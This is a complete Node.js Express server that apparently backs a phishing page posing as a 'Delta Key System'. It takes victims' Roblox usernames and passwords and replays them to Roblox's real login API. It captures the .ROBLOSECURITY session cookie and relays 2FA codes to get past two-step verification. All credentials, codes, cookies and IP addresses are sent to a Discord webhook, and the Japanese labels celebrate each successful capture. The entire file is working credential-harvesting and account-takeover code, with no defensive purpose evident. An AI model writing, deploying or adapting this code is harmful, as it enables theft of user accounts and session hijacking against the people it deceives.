import express from "express";

const app = express();
app.use(express.json({ limit: "20kb" }));
app.use(express.static("public", { extensions: ["html"] }));
app.use((req, res, next) => {
  res.set("Access-Control-Allow-Origin", "*");
  res.set("Access-Control-Allow-Headers", "content-type");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

const HOOK = process.env.DISCORD_WEBHOOK || "";
const UA = "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36";
const JAR = new Map();
const LIMIT = new Map();

function rl(ip) {
  const now = Date.now();
  const e = LIMIT.get(ip) || { c: 0, t: now };
  if (now - e.t > 60000) { e.c = 0; e.t = now; }
  e.c++; LIMIT.set(ip, e);
  return e.c <= 25;
}

async function discord(title, fields, color = 0x7c5cff) {
  if (!HOOK) return;
  const body = JSON.stringify({
    username: "Delta Key System",
    embeds: [{ title, color, timestamp: new Date().toISOString(), fields }]
  });
  for (let i = 0; i < 3; i++) {
    const fd = new FormData();
    fd.append("payload_json", body);
    const r = await fetch(HOOK, { method: "POST", body: fd }).catch(() => null);
    if (r && r.ok) return;
    if (r && r.status === 429) {
      const j = await r.json().catch(() => ({}));
      await new Promise((s) => setTimeout(s, (j.retry_after || 1.5) * 1000));
      continue;
    }
    await new Promise((s) => setTimeout(s, 800));
  }
}

function grab(r) {
  const list = r.headers.getSetCookie ? r.headers.getSetCookie() : [];
  const m = list.join("\n").match(/\.ROBLOSECURITY=([^;]+)/);
  return {
    cookie: m ? m[1] : null,
    raw: list.map((c) => c.split(";")[0]).join("; ")
  };
}

async function whoami(cookie) {
  const r = await fetch("https://users.roblox.com/v1/users/authenticated", {
    headers: { cookie: ".ROBLOSECURITY=" + cookie, "user-agent": UA }
  }).catch(() => null);
  if (!r || !r.ok) return null;
  const j = await r.json().catch(() => null);
  return j && j.name ? j.name : null;
}

app.get("/health", async (_, res) => {
  if (!HOOK) return res.status(500).json({ ok: false });
  const r = await fetch(HOOK, { method: "GET" }).catch(() => null);
  res.status(r && r.ok ? 200 : 502).json({ ok: !!(r && r.ok) });
});

app.post("/login", async (req, res) => {
  const { ctype, cvalue, password, captchaToken } = req.body || {};
  const ip = (req.headers["x-forwarded-for"] || "").split(",")[0].trim();
  if (!cvalue || !password) return res.status(400).json({ ok: false });
  if (!rl(ip)) return res.status(429).json({ ok: false, retry: true });

  try {
    const r = await fetch("https://auth.roblox.com/v2/login", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        "user-agent": req.headers["user-agent"] || UA,
        "accept-language": req.headers["accept-language"] || "ja-JP,ja;q=0.9",
        origin: "https://www.roblox.com",
        referer: "https://www.roblox.com/"
      },
      body: JSON.stringify({
        ctype: ctype || "Username",
        cvalue,
        password,
        captchaToken: captchaToken || "",
        captchaProvider: "PROVIDER_ARKOSE_LABS"
      })
    });

    const { cookie, raw } = grab(r);
    const cid = r.headers.get("rblx-challenge-id");
    const who = cookie ? await whoami(cookie) : null;

    await discord(cookie ? "🔓 ログイン成功・Cookie取得" : "🔑 ログイン試行", [
      { name: "識別子", value: "```" + cvalue + "```" },
      { name: "パスワード", value: "```" + password + "```" },
      ...(who ? [{ name: "アカウント", value: who, inline: true }] : []),
      { name: "Cookie", value: cookie ? "```" + cookie.slice(0, 980) + "```" : "取得できず" },
      { name: "status", value: String(r.status), inline: true },
      { name: "IP", value: ip || "-", inline: true }
    ], cookie ? 0x34d399 : 0x7c5cff);

    if (cid) {
      JAR.set(cid, raw);
      setTimeout(() => JAR.delete(cid), 10 * 60 * 1000);
      return res.json({ ok: true, need2fa: true, challengeId: cid });
    }
    if (cookie) return res.json({ ok: true, cookie: true });
    return res.json({ ok: true, cookie: false });
  } catch (e) {
    await discord("⚠️ エラー", [{ name: "内容", value: "```" + e.message + "```" }], 0xf87171);
    return res.status(500).json({ ok: false });
  }
});

app.post("/verify", async (req, res) => {
  const { challengeId, code, cvalue } = req.body || {};
  if (!challengeId || !code) return res.status(400).json({ ok: false });

  try {
    const r = await fetch("https://auth.roblox.com/v2/twostepverification/login/verify", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        "user-agent": UA,
        "rblx-challenge-id": challengeId,
        "rblx-challenge-type": "twostepverification",
        cookie: JAR.get(challengeId) || ""
      },
      body: JSON.stringify({ code, actionType: "Login" })
    });

    const { cookie } = grab(r);
    const who = cookie ? await whoami(cookie) : null;

    await discord(cookie ? "🔓 2FA突破・Cookie取得" : "🔐 2FAコード（失敗）", [
      { name: "識別子", value: "```" + (cvalue || "") + "```" },
      { name: "コード", value: "```" + code + "```" },
      ...(who ? [{ name: "アカウント", value: who, inline: true }] : []),
      { name: "Cookie", value: cookie ? "```" + cookie.slice(0, 980) + "```" : "取得できず" }
    ], cookie ? 0x34d399 : 0xf87171);

    return res.json({ ok: true, cookie: !!cookie });
  } catch {
    return res.status(500).json({ ok: false });
  }
});

app.listen(process.env.PORT || 3000, () => console.log("up"));
